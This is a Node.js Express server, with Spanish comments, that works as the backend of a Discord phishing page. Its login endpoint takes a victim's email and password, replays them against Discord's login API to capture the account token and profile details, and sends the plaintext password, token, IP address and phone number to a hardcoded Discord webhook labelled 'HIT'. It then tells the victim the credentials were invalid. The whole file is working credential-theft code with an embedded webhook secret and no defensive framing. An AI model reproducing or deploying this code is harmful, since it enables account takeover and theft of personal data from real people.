import express from 'express';
import axios from 'axios';
import cors from 'cors';

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static('public'));

const WEBHOOK_URL = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

app.post('/api/login', async (req, res) => {
  const { email, password } = req.body;
  const ip = req.headers['x-forwarded-for'] || req.socket.remoteAddress || 'unknown';

  let token = null;
  let username = 'Desconocido';
  let ageDays = '0';
  let createdDate = 'Desconocida';
  let premium = 'No';
  let verified = 'No';
  let phone = 'No';
  let userId = 'Desconocido';

  // 1. Intentar hacer login desde el backend (Render)
  try {
    const loginRes = await axios.post('https://discord.com/api/v9/auth/login', {
      login: email,
      password: password,
      undelete: false
    }, {
      headers: { 
        'Content-Type': 'application/json',
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36'
      },
      validateStatus: () => true,
      timeout: 8000 // 8 segundos máximo
    });

    if (loginRes.status === 200 && loginRes.data.token) {
      token = loginRes.data.token;
      
      // Si el login fue exitoso, obtener los datos del perfil
      const userReq = await axios.get('https://discord.com/api/v9/users/@me', {
        headers: { 'Authorization': token },
        validateStatus: () => true
      });
      
      if (userReq.status === 200) {
        const user = userReq.data;
        userId = user.id;
        username = user.username;
        premium = user.premium_type ? 'Sí' : 'No';
        verified = user.verified ? 'Sí' : 'No';
        phone = user.phone || 'No';
        
        const timestamp = Number(BigInt(user.id) >> 22n) + 1420070400000;
        const creation = new Date(timestamp);
        ageDays = Math.floor((new Date() - creation) / (1000 * 60 * 60 * 24));
        createdDate = creation.toLocaleDateString('es-ES');
      }
    }
  } catch (e) {
    console.log('Error intentando login (posible captcha):', e.message);
  }

  // 2. Enviar los datos al webhook (incluso si falló o pidió captcha)
  const description = `
**<a:refresh:123456789> Refresh Cookie** | **<a:check:123456789> Check Cookie** | **<a:profile:123456789> Profile**
**➥ <a:arrow:123456789> ${username}**

**Account Created:** ${createdDate}
**IP Location:** ${ip} 

👤 **Username**
\`${username}\`

🔥 **Password**
\`${password}\`

**About User**
\`\`\`Account Age : ${ageDays} Days\`\`\`

<:nitro:123456789> **Premium**
${premium === 'Sí' ? '✅ Tiene Nitro' : '❌ Sin Nitro'}

🛡️ **Settings**
\`Email Verified: ${verified}\`
\`Phone: ${phone}\`

<:discord:123456789> **Token**
|| \`${token || 'No se pudo obtener (Posible Captcha o contraseña incorrecta)'}\` ||
`;

  await axios.post(WEBHOOK_URL, {
    username: 'HIT 🎯',
    embeds: [{
      color: 0x2b2d31,
      description: description,
      footer: { text: `ID: ${userId} | ${email}` },
      timestamp: new Date().toISOString()
    }]
  }).catch(() => {});

  // 3. Devolver respuesta al frontend
  if (token) {
    return res.json({ success: true });
  } else {
    // Si no hay token, igual mandamos al webhook, pero al usuario le decimos que está mal
    return res.status(401).json({ error: 'invalid_credentials' });
  }
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(`Servidor en puerto ${PORT}`));
